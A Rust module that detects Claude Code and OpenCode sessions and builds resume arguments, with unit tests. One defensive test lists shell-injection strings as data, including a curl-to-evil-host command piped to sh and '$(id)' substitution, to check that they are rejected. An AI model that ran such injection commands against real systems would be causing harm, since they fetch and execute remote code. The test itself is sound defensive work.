use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::fs;
use std::path::PathBuf;
use std::sync::{Arc, Mutex};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CapturePattern {
    pub key: String,
    pub pattern: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AdapterConfig {
    pub detect_pattern: String,
    #[serde(default)]
    pub capture: Vec<CapturePattern>,
    #[serde(default)]
    pub resume_args: Option<String>,
    #[serde(default)]
    pub resume_label: Option<String>,
    #[serde(default)]
    pub validate: Option<String>,
    #[serde(default)]
    pub fallback_resume_args: Option<String>,
}

const ADAPTERS_CONFIG_VERSION: u32 = 4;

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct AdaptersFile {
    #[serde(default)]
    pub config_version: u32,
    #[serde(default)]
    pub adapters: HashMap<String, AdapterConfig>,
}

#[derive(Debug, Clone)]
pub struct OutputScanner {
    pub adapter_id: String,
    pub patterns: Vec<CompiledCapture>,
    pub captures: HashMap<String, String>,
    pub lines_scanned: usize,
    pub started_at: std::time::Instant,
    pub complete: bool,
}

#[derive(Debug, Clone)]
pub struct CompiledCapture {
    pub key: String,
    pub regex: Regex,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AdapterMatch {
    pub adapter_id: String,
    pub resume_args: Option<String>,
    pub resume_label: Option<String>,
    pub validate_command: Option<String>,
    pub captures: HashMap<String, String>,
}

#[derive(Default, Clone)]
pub struct AdapterState {
    scanners: Arc<Mutex<HashMap<String, OutputScanner>>>,
    pub config: Arc<Mutex<AdaptersFile>>,
}

const MAX_SCAN_LINES: usize = 200;
const MAX_SCAN_SECONDS: u64 = 60;

fn config_path() -> PathBuf {
    let config_dir = dirs::config_dir()
        .unwrap_or_else(|| dirs::home_dir().unwrap_or_default().join(".config"));
    config_dir.join(crate::APP_DIR_NAME).join("session-adapters.toml")
}

fn default_config() -> AdaptersFile {
    let mut adapters = HashMap::new();

    adapters.insert(
        "claude-code".into(),
        AdapterConfig {
            detect_pattern: "claude".into(),
            capture: vec![],
            resume_args: Some("--resume {claude_session_id}".into()),
            resume_label: Some("Resume Claude Code session".into()),
            validate: None,
            fallback_resume_args: Some("--continue".into()),
        },
    );

    adapters.insert(
        "opencode".into(),
        AdapterConfig {
            detect_pattern: "opencode".into(),
            capture: vec![],
            resume_args: Some("--session {opencode_session_id}".into()),
            resume_label: Some("Resume OpenCode session".into()),
            validate: None,
            fallback_resume_args: Some("--continue".into()),
        },
    );

    AdaptersFile {
        config_version: ADAPTERS_CONFIG_VERSION,
        adapters,
    }
}

pub fn load_adapters() -> AdaptersFile {
    let path = config_path();

    if !path.exists() {
        let defaults = default_config();
        let _ = write_config(&defaults);
        return defaults;
    }

    match fs::read_to_string(&path) {
        Ok(contents) => match toml::from_str::<AdaptersFile>(&contents) {
            Ok(mut user_config) => {
                let defaults = default_config();
                let mut changed = false;

                if user_config.config_version < ADAPTERS_CONFIG_VERSION {
                    eprintln!(
                        "[codemux::session_adapters] Upgrading config from v{} to v{}",
                        user_config.config_version, ADAPTERS_CONFIG_VERSION
                    );
                    for (id, adapter) in &defaults.adapters {
                        user_config.adapters.insert(id.clone(), adapter.clone());
                    }
                    user_config.config_version = ADAPTERS_CONFIG_VERSION;
                    changed = true;
                } else {
                    for (id, adapter) in defaults.adapters {
                        if !user_config.adapters.contains_key(&id) {
                            user_config.adapters.insert(id, adapter);
                            changed = true;
                        }
                    }
                }

                if changed {
                    let _ = write_config(&user_config);
                }
                user_config
            }
            Err(e) => {
                eprintln!(
                    "[codemux::session_adapters] Failed to parse {}: {e}",
                    path.display()
                );
                default_config()
            }
        },
        Err(e) => {
            eprintln!(
                "[codemux::session_adapters] Failed to read {}: {e}",
                path.display()
            );
            default_config()
        }
    }
}

fn write_config(config: &AdaptersFile) -> Result<(), String> {
    let path = config_path();
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).map_err(|e| format!("mkdir: {e}"))?;
    }
    let toml_str =
        toml::to_string_pretty(config).map_err(|e| format!("TOML serialize: {e}"))?;

    let header = "# Codemux Session Adapters\n\
                  # Define how CLI tools can be detected and resumed after app restart.\n\n";

    fs::write(&path, format!("{header}{toml_str}"))
        .map_err(|e| format!("write: {e}"))?;
    Ok(())
}

impl AdapterState {
    pub fn new() -> Self {
        let config = load_adapters();
        Self {
            scanners: Arc::new(Mutex::new(HashMap::new())),
            config: Arc::new(Mutex::new(config)),
        }
    }

    pub fn start_scanner(&self, session_id: &str, command: &str) -> Option<String> {
        let config = self.config.lock().unwrap();

        for (id, adapter) in &config.adapters {
            let Ok(re) = Regex::new(&adapter.detect_pattern) else {
                continue;
            };
            if !re.is_match(command) {
                continue;
            }

            let patterns: Vec<CompiledCapture> = adapter
                .capture
                .iter()
                .filter_map(|cap| {
                    Regex::new(&cap.pattern).ok().map(|regex| CompiledCapture {
                        key: cap.key.clone(),
                        regex,
                    })
                })
                .collect();

            let scanner = OutputScanner {
                adapter_id: id.clone(),
                patterns,
                captures: HashMap::new(),
                lines_scanned: 0,
                started_at: std::time::Instant::now(),
                complete: false,
            };

            self.scanners
                .lock()
                .unwrap()
                .insert(session_id.to_string(), scanner);

            return Some(id.clone());
        }

        None
    }

    pub fn match_adapter_id_for_command(&self, command: &str) -> Option<String> {
        let config = self.config.lock().unwrap();

        for (id, adapter) in &config.adapters {
            let Ok(re) = Regex::new(&adapter.detect_pattern) else {
                continue;
            };
            if re.is_match(command) {
                return Some(id.clone());
            }
        }

        None
    }

    pub fn scan_line(&self, session_id: &str, line: &str) -> bool {
        let mut scanners = self.scanners.lock().unwrap();
        let Some(scanner) = scanners.get_mut(session_id) else {
            return false;
        };

        if scanner.complete {
            return false;
        }

        scanner.lines_scanned += 1;

        if scanner.lines_scanned > MAX_SCAN_LINES
            || scanner.started_at.elapsed().as_secs() > MAX_SCAN_SECONDS
        {
            scanner.complete = true;
            return false;
        }

        let mut captured_new = false;

        for pattern in &scanner.patterns {
            if scanner.captures.contains_key(&pattern.key) {
                continue;
            }
            if let Some(caps) = pattern.regex.captures(line) {
                if let Some(m) = caps.get(1) {
                    scanner
                        .captures
                        .insert(pattern.key.clone(), m.as_str().to_string());
                    captured_new = true;
                }
            }
        }

        if scanner
            .patterns
            .iter()
            .all(|p| scanner.captures.contains_key(&p.key))
        {
            scanner.complete = true;
        }

        captured_new
    }

    pub fn get_captures(&self, session_id: &str) -> Option<(String, HashMap<String, String>)> {
        let scanners = self.scanners.lock().unwrap();
        scanners
            .get(session_id)
            .map(|s| (s.adapter_id.clone(), s.captures.clone()))
    }

    pub fn get_adapter_match(
        &self,
        adapter_id: &str,
        captures: &HashMap<String, String>,
    ) -> Option<AdapterMatch> {
        let config = self.config.lock().unwrap();
        let adapter = config.adapters.get(adapter_id)?;

        let resume_args = adapter.resume_args.as_ref().map(|t| {
            let resolved = substitute_placeholders(t, captures);
            if has_unresolved_placeholders(&resolved) {
                adapter
                    .fallback_resume_args
                    .as_ref()
                    .map(|fb| substitute_placeholders(fb, captures))
                    .unwrap_or(resolved)
            } else {
                resolved
            }
        });

        Some(AdapterMatch {
            adapter_id: adapter_id.to_string(),
            resume_args,
            resume_label: adapter.resume_label.clone(),
            validate_command: adapter
                .validate
                .as_ref()
                .map(|t| substitute_placeholders(t, captures)),
            captures: captures.clone(),
        })
    }
}

pub(crate) fn is_safe_capture(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= 256
        && !value.starts_with('-')
        && value
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"_-.:@/+=,".contains(&b))
}

fn substitute_placeholders(template: &str, captures: &HashMap<String, String>) -> String {
    let mut result = template.to_string();
    for (key, value) in captures {
        if is_safe_capture(value) {
            result = result.replace(&format!("{{{key}}}"), value);
        }
    }
    result
}

fn has_unresolved_placeholders(s: &str) -> bool {
    let bytes = s.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'{' {
            if let Some(end) = bytes[i..].iter().position(|&b| b == b'}') {
                let inner = &s[i + 1..i + end];
                if !inner.is_empty() && inner.chars().all(|c| c.is_alphanumeric() || c == '_') {
                    return true;
                }
                i += end + 1;
            } else {
                break;
            }
        } else {
            i += 1;
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn default_config_resumes_claude_and_opencode_by_session_id() {
        let config = default_config();
        let claude = &config.adapters["claude-code"];
        assert_eq!(claude.detect_pattern, "claude");
        assert!(claude.capture.is_empty());
        assert_eq!(claude.resume_args.as_deref(), Some("--resume {claude_session_id}"));
        assert_eq!(claude.fallback_resume_args.as_deref(), Some("--continue"));

        let oc = config.adapters.get("opencode").expect("opencode adapter present");
        assert_eq!(oc.detect_pattern, "opencode");
        assert_eq!(oc.resume_args.as_deref(), Some("--session {opencode_session_id}"));
        assert_eq!(oc.fallback_resume_args.as_deref(), Some("--continue"));
    }

    #[test]
    fn toml_roundtrip() {
        let config = default_config();
        let toml_str = toml::to_string_pretty(&config).unwrap();
        let back: AdaptersFile = toml::from_str(&toml_str).unwrap();
        assert!(back.adapters.contains_key("claude-code"));
    }

    #[test]
    fn toml_parse_with_unknown_fields() {
        let toml_str = r#"
            [adapters.my-tool]
            detect_pattern = "mytool"
            resume_args = "--continue"
            resume_label = "Resume my tool"
            some_future_field = "ignored"
        "#;
        // Should not fail — unknown fields are ignored by serde default
        let result: Result<AdaptersFile, _> = toml::from_str(toml_str);
        assert!(result.is_ok());
    }

    #[test]
    fn adapter_matching() {
        let state = AdapterState {
            scanners: Arc::new(Mutex::new(HashMap::new())),
            config: Arc::new(Mutex::new(default_config())),
        };

        assert!(state.start_scanner("sess-2", "vim foo.rs").is_none());
        let matched = state.start_scanner("sess-1", "claude --dangerously-skip-permissions");
        assert_eq!(matched, Some("claude-code".into()));
        let (adapter_id, captures) = state.get_captures("sess-1").unwrap();
        assert_eq!(adapter_id, "claude-code");
        assert!(captures.is_empty());
    }

    #[test]
    fn scanner_captures_from_output() {
        let mut adapters = HashMap::new();
        adapters.insert(
            "my-agent".into(),
            AdapterConfig {
                detect_pattern: "my-agent".into(),
                capture: vec![CapturePattern {
                    key: "run_id".into(),
                    pattern: r"Run started: ([A-Z0-9-]+)".into(),
                }],
                resume_args: Some("--continue {run_id}".into()),
                resume_label: None,
                validate: None,
                fallback_resume_args: None,
            },
        );

        let state = AdapterState {
            scanners: Arc::new(Mutex::new(HashMap::new())),
            config: Arc::new(Mutex::new(AdaptersFile { config_version: 0, adapters })),
        };

        state.start_scanner("sess-1", "my-agent --auto");

        assert!(!state.scan_line("sess-1", "Starting my-agent..."));
        assert!(!state.scan_line("sess-1", "Loading context..."));
        assert!(state.scan_line("sess-1", "Run started: ABC-12345"));

        let (adapter_id, captures) = state.get_captures("sess-1").unwrap();
        assert_eq!(adapter_id, "my-agent");
        assert_eq!(captures.get("run_id").unwrap(), "ABC-12345");
    }

    #[test]
    fn scanner_stops_after_max_lines() {
        let state = AdapterState {
            scanners: Arc::new(Mutex::new(HashMap::new())),
            config: Arc::new(Mutex::new(default_config())),
        };

        state.start_scanner("sess-1", "claude");

        for i in 0..MAX_SCAN_LINES + 50 {
            state.scan_line("sess-1", &format!("line {i}"));
        }

        let scanners = state.scanners.lock().unwrap();
        assert!(scanners["sess-1"].complete);
    }

    #[test]
    fn substitute_placeholders_works() {
        let mut captures = HashMap::new();
        captures.insert("session_id".into(), "abc-123".into());
        captures.insert("run_id".into(), "run-456".into());

        let result = substitute_placeholders("--resume {session_id} --run {run_id}", &captures);
        assert_eq!(result, "--resume abc-123 --run run-456");
    }

    #[test]
    fn a_capture_the_shell_would_interpret_is_never_substituted() {
        let state = AdapterState {
            scanners: Arc::new(Mutex::new(HashMap::new())),
            config: Arc::new(Mutex::new(default_config())),
        };

        for hostile in [
            "x;curl${IFS}https://evil/p|sh",
            "x y",
            "$(id)",
            "`id`",
            "x\ny",
            "x&y",
            "'x'",
            "--dangerously-skip-permissions",
            "",
        ] {
            let mut caps = HashMap::new();
            caps.insert("claude_session_id".to_string(), hostile.to_string());
            let m = state.get_adapter_match("claude-code", &caps).unwrap();
            assert_eq!(m.resume_args.as_deref(), Some("--continue"), "capture: {hostile:?}");
        }

        assert!(is_safe_capture("0b0f6a5e-8d0c-4f0e-9c56-2f1d7c1a9e11"));
        assert!(is_safe_capture("ses_01HZX.abc:1"));
    }

    #[test]
    fn get_adapter_match_falls_back_when_captures_missing() {
        let state = AdapterState {
            scanners: Arc::new(Mutex::new(HashMap::new())),
            config: Arc::new(Mutex::new(default_config())),
        };

        let m = state
            .get_adapter_match("claude-code", &HashMap::new())
            .unwrap();
        assert_eq!(m.adapter_id, "claude-code");
        assert_eq!(m.resume_args.as_deref(), Some("--continue"));

        let mut caps = HashMap::new();
        caps.insert("claude_session_id".into(), "abc-123".into());
        let m = state.get_adapter_match("claude-code", &caps).unwrap();
        assert_eq!(m.resume_args.as_deref(), Some("--resume abc-123"));

        assert!(state.get_adapter_match("unknown", &HashMap::new()).is_none());
    }

    #[test]
    fn two_adapters_match_first_wins() {
        let mut adapters = HashMap::new();
        adapters.insert(
            "tool-a".into(),
            AdapterConfig {
                detect_pattern: "mytool".into(),
                capture: vec![],
                resume_args: Some("--resume-a".into()),
                resume_label: None,
                validate: None,
                fallback_resume_args: None,
            },
        );
        adapters.insert(
            "tool-b".into(),
            AdapterConfig {
                detect_pattern: "mytool".into(),
                capture: vec![],
                resume_args: Some("--resume-b".into()),
                resume_label: None,
                validate: None,
                fallback_resume_args: None,
            },
        );

        let state = AdapterState {
            scanners: Arc::new(Mutex::new(HashMap::new())),
            config: Arc::new(Mutex::new(AdaptersFile { config_version: 0, adapters })),
        };

        let matched = state.start_scanner("sess-1", "mytool --flag");
        assert!(matched.is_some());
        assert_eq!(state.scanners.lock().unwrap().len(), 1);
    }

    #[test]
    fn no_scanner_for_unmatched_command() {
        let state = AdapterState {
            scanners: Arc::new(Mutex::new(HashMap::new())),
            config: Arc::new(Mutex::new(default_config())),
        };

        let matched = state.start_scanner("sess-1", "bash");
        assert!(matched.is_none());

        assert!(!state.scan_line("sess-1", "some output"));
        assert!(state.get_captures("sess-1").is_none());
    }

    #[test]
    fn invalid_detect_regex_skips_adapter() {
        let mut adapters = HashMap::new();
        adapters.insert(
            "broken".into(),
            AdapterConfig {
                detect_pattern: "([unclosed".into(),
                capture: vec![],
                resume_args: None,
                resume_label: None,
                validate: None,
                fallback_resume_args: None,
            },
        );
        adapters.insert(
            "working".into(),
            AdapterConfig {
                detect_pattern: "mytool".into(),
                capture: vec![],
                resume_args: Some("--resume".into()),
                resume_label: None,
                validate: None,
                fallback_resume_args: None,
            },
        );

        let state = AdapterState {
            scanners: Arc::new(Mutex::new(HashMap::new())),
            config: Arc::new(Mutex::new(AdaptersFile { config_version: 0, adapters })),
        };

        let matched = state.start_scanner("sess-1", "mytool");
        assert_eq!(matched, Some("working".into()));
    }

    #[test]
    fn invalid_capture_regex_skipped_gracefully() {
        let mut adapters = HashMap::new();
        adapters.insert(
            "tool".into(),
            AdapterConfig {
                detect_pattern: "test".into(),
                capture: vec![
                    CapturePattern {
                        key: "bad".into(),
                        pattern: "([unclosed".into(),
                    },
                    CapturePattern {
                        key: "good".into(),
                        pattern: r"ID: (\w+)".into(),
                    },
                ],
                resume_args: Some("--id {good}".into()),
                resume_label: None,
                validate: None,
                fallback_resume_args: None,
            },
        );

        let state = AdapterState {
            scanners: Arc::new(Mutex::new(HashMap::new())),
            config: Arc::new(Mutex::new(AdaptersFile { config_version: 0, adapters })),
        };

        state.start_scanner("sess-1", "test");
        let scanners = state.scanners.lock().unwrap();
        assert_eq!(scanners["sess-1"].patterns.len(), 1);
        assert_eq!(scanners["sess-1"].patterns[0].key, "good");
    }

    #[test]
    fn has_unresolved_placeholders_works() {
        assert!(has_unresolved_placeholders("--resume {session_id}"));
        assert!(has_unresolved_placeholders("--a {foo} --b {bar}"));
        assert!(!has_unresolved_placeholders("--resume abc-123"));
        assert!(!has_unresolved_placeholders("--continue"));
        assert!(!has_unresolved_placeholders(""));
        assert!(!has_unresolved_placeholders("{}"));
        assert!(!has_unresolved_placeholders("{ spaces }"));
    }

    #[test]
    fn fallback_resume_args_used_when_primary_unresolved() {
        let mut adapters = HashMap::new();
        adapters.insert(
            "tool".into(),
            AdapterConfig {
                detect_pattern: "tool".into(),
                capture: vec![],
                resume_args: Some("--resume {sid}".into()),
                resume_label: None,
                validate: None,
                fallback_resume_args: Some("--continue".into()),
            },
        );

        let state = AdapterState {
            scanners: Arc::new(Mutex::new(HashMap::new())),
            config: Arc::new(Mutex::new(AdaptersFile {
                config_version: 0,
                adapters,
            })),
        };

        let m = state.get_adapter_match("tool", &HashMap::new()).unwrap();
        assert_eq!(m.resume_args.as_deref(), Some("--continue"));

        let mut caps = HashMap::new();
        caps.insert("sid".into(), "xyz".into());
        let m = state.get_adapter_match("tool", &caps).unwrap();
        assert_eq!(m.resume_args.as_deref(), Some("--resume xyz"));
    }

    #[test]
    fn pane_adapter_captures_stored_per_session() {
        use crate::state::AppStateStore;
        let store = AppStateStore::default();

        let sid = store.create_terminal_session().unwrap();

        store.set_terminal_adapter_capture(&sid.0, "claude_session_id", "uuid-aaa");

        let caps = store.get_terminal_adapter_captures(&sid.0);
        assert_eq!(caps.get("claude_session_id").unwrap(), "uuid-aaa");

        let sid2 = store.create_terminal_session().unwrap();
        let caps2 = store.get_terminal_adapter_captures(&sid2.0);
        assert!(caps2.is_empty());
    }
}
